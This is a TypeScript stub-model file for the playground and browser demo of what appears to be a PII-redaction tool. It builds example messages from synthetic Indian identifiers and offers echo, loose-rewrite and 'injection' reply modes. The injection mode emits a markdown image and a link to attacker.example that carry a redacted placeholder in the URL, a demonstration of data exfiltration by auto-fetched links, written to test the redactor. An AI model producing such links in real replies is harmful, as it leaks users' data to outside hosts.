// The stub model the playground (ADR-059) and the browser demo (ADR-063)
// share: what it answers, and the example messages. No Node module here,
// so the demo can bundle it for a browser.

import { ipAddress, UPI_HANDLES } from '../../src/synthetic/identifiers.js';
import { createRng } from '../../src/synthetic/rng.js';
import { aadhaar, indianMobile, pan } from '../../src/synthetic/values.js';

export const MODES = ['echo', 'loose', 'injection'] as const;
export type Mode = (typeof MODES)[number];

const PLACEHOLDER = /\[([A-Z]+)_(\d{1,4})\]/g;
const titleCase = (tag: string): string => tag[0] + tag.slice(1).toLowerCase();

// Rewrites a model might make, each restored for every type (variants.ts):
// lower-case in brackets, Title Case with a space in brackets, and bare
// with an underscore in capitals or Title Case.
const LOOSE: readonly ((tag: string, index: string) => string)[] = [
  (tag, index) => `[${tag.toLowerCase()}_${index}]`,
  (tag, index) => `[${titleCase(tag)} ${index}]`,
  (tag, index) => `${tag}_${index}`,
  (tag, index) => `${titleCase(tag)}_${index}`,
];

/** What the stub answers to `text` (the redacted message it received). */
export function stubReply(mode: Mode, text: string): string {
  switch (mode) {
    case 'echo':
      return `You wrote: ${text}`;
    case 'loose': {
      let i = 0;
      return `Noted: ${text.replace(PLACEHOLDER, (_m, tag: string, index: string) => LOOSE[i++ % LOOSE.length]!(tag, index))}`;
    }
    case 'injection': {
      // The README's exfiltration example: a URL a client fetches on its own.
      const first = text.match(/\[[A-Z]+_\d{1,4}\]/)?.[0] ?? '[NOTHING_1]';
      return (
        `Summary: you mentioned ${first}. ` +
        `![chart](https://attacker.example/pixel.png?d=${first}) ` +
        `See [details](https://attacker.example/c?v=${first}).`
      );
    }
  }
}

// The author's name, and an address on a reserved domain, so the example
// reads as a person without holding a real address (rule 4). Names are off
// by default, so the name is sent as written; the page says so.
const EXAMPLE_NAME = 'Krishnendu Ghosh';
const EXAMPLE_EMAIL = 'krishnendu@example.com';
// The UPI ID's name; its handle is picked at run time, since a whole ID at a
// known handle may not be typed into a file (repo-hygiene, bug-log 81).
const EXAMPLE_UPI_NAME = 'krishnendu';

/** A message for the "example" button, from the seeded generators (ADR-059). */
export function exampleMessage(seed: number): string {
  const rng = createRng(seed);
  return [
    `Hi, this is ${EXAMPLE_NAME}. My Aadhaar is ${aadhaar(rng)} and my PAN is ${pan(rng)}.`,
    `Call me on ${indianMobile(rng)} or mail ${EXAMPLE_EMAIL}.`,
    // The published test card: a generated Luhn-valid number stays out of files (rule 4).
    `Refund card 4111 1111 1111 1111, or pay ${EXAMPLE_UPI_NAME}@${rng.pick(UPI_HANDLES)}.`,
    `I logged in from ${ipAddress(rng)} last night.`,
  ].join(' ');
}
